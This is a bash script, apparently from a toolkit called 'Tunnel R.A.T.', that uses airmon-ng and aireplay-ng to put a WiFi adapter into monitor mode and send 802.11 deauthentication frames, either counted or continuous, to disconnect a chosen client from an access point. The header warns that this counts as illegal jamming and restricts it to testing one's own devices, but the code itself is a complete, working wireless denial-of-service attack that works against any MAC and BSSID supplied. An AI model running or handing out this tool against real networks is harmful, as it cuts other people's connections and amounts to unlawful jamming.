#!/bin/bash
# ============================================================================
#  Tunnel R.A.T. — Deauth  (authorized testing ONLY)
# ----------------------------------------------------------------------------
#  Sends 802.11 deauthentication frames to disconnect a client from an AP.
#
#  READ THIS FIRST:
#  * This is a DISRUPTION/TEST tool, NOT access control. A deauth'd device
#    reconnects — to actually keep a device off YOUR network, use the
#    net-defense.sh "block" command (firewall) instead.
#  * Deauth can spill to nearby devices and is treated as JAMMING, which is
#    ILLEGAL in most jurisdictions even on your own network. Only use it
#    against devices YOU OWN, on YOUR OWN AP, to test their resilience.
#  * Modern devices (WPA3 / 802.11w protected management frames) ignore it.
#
#  Usage:
#    deauth.sh <client-MAC> <AP-BSSID> [channel] [count]
#      count 0 = continuous until Ctrl-C / pkill aireplay-ng
# ============================================================================

set -u
[ -f /opt/tunnel-rat/tr-lib.sh ] && source /opt/tunnel-rat/tr-lib.sh

CLIENT="${1:-}"
BSSID="${2:-}"
CH="${3:-6}"
COUNT="${4:-10}"

if [ -z "$CLIENT" ] || [ -z "$BSSID" ]; then
  echo "Usage: deauth.sh <client-MAC> <AP-BSSID> [channel] [count]"
  echo "  (authorized testing of your own devices only)"
  exit 1
fi

IFACE="$(tr_find_adapter 2>/dev/null)"
IFACE="${IFACE:-${TR_ROGUE_IFACE:-}}"
if [ -z "$IFACE" ]; then
  echo "ERROR: no USB WiFi adapter found. Plug one in or set TR_ADAPTER."
  exit 1
fi

if ! tr_has_monitor "$IFACE"; then
  echo "ERROR: adapter $IFACE does not support monitor mode — deauth not possible"
  echo "on this hardware. (A device that supports monitor+injection is required.)"
  exit 1
fi

echo "=== Deauth (authorized testing) — $(date) ==="
echo "Target client: $CLIENT   AP: $BSSID   ch $CH   count ${COUNT}"
echo "Reminder: this disrupts, it does not block. Use net-defense block to keep a device off."
echo ""

airmon-ng check kill 2>/dev/null
airmon-ng start "$IFACE" "$CH" 2>/dev/null
MON="${IFACE}mon"
ip link show "$MON" >/dev/null 2>&1 || MON="$IFACE"

# -0 = deauth, count packets (0 = continuous), -a AP, -c client
aireplay-ng -0 "$COUNT" -a "$BSSID" -c "$CLIENT" "$MON"

airmon-ng stop "$MON" 2>/dev/null
systemctl restart NetworkManager 2>/dev/null
echo ""
echo "Done. Restored managed mode. (The device will reconnect — that's expected.)"
